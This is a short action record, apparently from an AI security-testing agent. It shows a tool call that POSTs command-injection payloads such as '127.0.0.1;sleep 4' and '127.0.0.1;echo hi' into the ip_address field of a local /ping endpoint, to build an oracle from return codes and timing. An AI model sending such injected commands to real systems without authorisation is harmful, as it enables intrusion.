# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"判定 oracle 依据（返回码/输出/时延）","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"ip_address":"{{params(p)}}"},"fuzztag":true,"max-body-size":1024,"method":"POST","timeout":40,"url":"http://127.0.0.1:32946/ping","variables":{"p":["127.0.0.1;false","127.0.0.1;echo hi","127.0.0.1;sleep 4","127.0.0.1;true"]}},"identifier":"oracle_probe"}
```

